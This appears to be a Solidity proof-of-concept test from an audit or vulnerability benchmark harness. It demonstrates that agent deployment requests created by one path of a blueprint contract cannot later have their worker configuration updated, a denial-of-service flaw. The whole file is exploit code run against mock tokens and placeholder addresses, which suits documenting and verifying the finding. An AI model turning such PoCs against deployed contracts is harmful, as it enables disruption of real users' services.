// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.26;
import "./ExhibitHarness.sol";

contract Exploit_351_L09_r2 is ExhibitHarness {
    address constant USER = address(0xBEEF);
    address constant WORKER = address(0xCAFE);
    address constant ATTACKER = address(0xA77AC);
    bytes32 constant PROJECT_A = bytes32(uint256(1));
    bytes32 constant PROJECT_B = bytes32(uint256(2));
    string constant PROPOSAL = "proposal";
    string constant SERVER_URL = "url";

    function exploit() internal override {
        _impact("token_decimals", 18);
        _impact("dos_blocked", 1);
        _victim(USER);
        _attacker(ATTACKER);
        _protocol(address(blueprint));

        // Admin setup
        blueprint.addPaymentAddress(address(mockToken));
        blueprint.setCreateAgentTokenCost(address(mockToken), 100e18);
        blueprint.setUpdateCreateAgentTokenCost(address(mockToken), 0);

        // Fund and approve
        mockToken.mint(USER, 1000e18);
        mockToken.mint(ATTACKER, 1000e18);
        vm.prank(USER);
        mockToken.approve(address(blueprint), 1000e18);
        vm.prank(ATTACKER);
        mockToken.approve(address(blueprint), 1000e18);

        // Before probe: legitimate update via createAgent path (deploymentOwners set)
        vm.prank(USER);
        bytes32 reqA = blueprint.createAgentWithToken(
            PROJECT_A, PROPOSAL, address(0), SERVER_URL, address(mockToken)
        );
        vm.prank(WORKER);
        blueprint.submitDeploymentRequest(PROJECT_A, reqA);

        bytes memory updateDataA = abi.encodeWithSelector(
            blueprint.updateWorkerDeploymentConfig.selector,
            address(mockToken), PROJECT_A, reqA, "configA"
        );
        vm.prank(USER);
        (bool okBefore,) = _probe("updateConfig", address(blueprint), updateDataA);
        assertTrue(okBefore, "before probe should succeed");

        // Attack: attacker creates direct request (deploymentOwners NOT set)
        vm.prank(ATTACKER);
        bytes32 reqB = blueprint.createProjectIDAndDeploymentRequest(PROJECT_B, PROPOSAL, SERVER_URL);
        vm.prank(WORKER);
        blueprint.submitDeploymentRequest(PROJECT_B, reqB);

        // After probe: attacker tries to update direct request -> fails
        bytes memory updateDataB = abi.encodeWithSelector(
            blueprint.updateWorkerDeploymentConfig.selector,
            address(mockToken), PROJECT_B, reqB, "configB"
        );
        vm.prank(ATTACKER);
        (bool okAfter,) = _probe("updateConfig", address(blueprint), updateDataB);
        assertFalse(okAfter, "after probe should fail");
    }
}
